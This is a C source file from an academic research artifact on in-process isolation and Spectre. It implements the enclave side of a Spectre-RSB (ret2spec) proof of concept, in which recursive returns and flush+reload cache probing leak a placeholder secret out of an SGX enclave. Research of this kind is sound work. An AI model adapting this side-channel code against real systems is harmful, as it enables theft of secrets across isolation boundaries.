/*
 * Part of the artifact of "SoK: In-Process Isolation in the Era of Spectre Attacks".
 *
 * The enclave project structure is based on the SampleEnclave of the Intel SGX SDK,
 * Copyright (C) 2011-2021 Intel Corporation. All rights reserved. (BSD 3-Clause License)
 * The Spectre-RSB attack (ret2spec) is a modified C port of demos/ret2spec_sa.cc,
 * demos/ret2spec_common.cc and demos/utils.cc from
 * Google SafeSide (https://github.com/google/safeside, commit 31dca2d),
 * Copyright (c) 2020, Google LLC (BSD 3-Clause License).
 * See PROVENANCE.md and THIRD_PARTY_LICENSES.md in the root of the repository.
 */
#include <stdarg.h>
#include <stdio.h>      /* vsnprintf */
#include <string.h>
#include <stdlib.h>
#include <stdarg.h>

#include "Enclave.h"
#include "Enclave_t.h"  /* print_string */

#include "libcache/cacheutils.h"

#define enclave_printf       printf

//#define DEBUG_PRINT
#define SECRET "INACCESSIBLESECRET"

char leaked[sizeof(SECRET)];

int printf(const char *fmt, ...)
{
    char buf[BUFSIZ] = {'\0'};
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, BUFSIZ, fmt, ap);
    va_end(ap);
    ocall_print_string(buf);
    return 0;
}

static void NopFunction() {}

int ReturnFalse(uint64_t counter){
    if (counter > 0) {
        if (ReturnFalse(counter - 1) == 1) {
            //encode secret directly (the secret is the return value of the victim function (1))
            cache_encode('S');
        }
    } else {
        // Increase the interference if running cross-address-space.
        NopFunction();
    }
  return 0;
}

void ecall_init_attack(uint64_t meme){
    pagesize = 4096;
    if(!CACHE_MISS)
        CACHE_MISS = detect_flush_reload_threshold();
#ifdef DEBUG_PRINT
    enclave_printf("[\x1b[33m*\x1b[0m] Flush+Reload Threshold: \x1b[33m%zd\x1b[0m\n", CACHE_MISS);
#endif
    mem = (char*)meme;

    memset(leaked, ' ', sizeof(leaked));
    leaked[sizeof(SECRET) - 1] = 0;

    flush_shared_memory();
}

void ecall_encode(char c){
    cache_encode(c);
}

int ecall_return_false(uint64_t counter){
    ReturnFalse(counter);
    return 0;
}

int ecall_cache_decode(int index){
    for (int i = 0; i < 256; i++) {
      int mix_i = ((i * 167) + 13) & 255; // avoid prefetcher
      if (flush_reload(mem + mix_i * pagesize)) {
        if (mix_i == 'S') {
          // Found a candidate
          return 1;
        }
      }
    }
    return 0;
}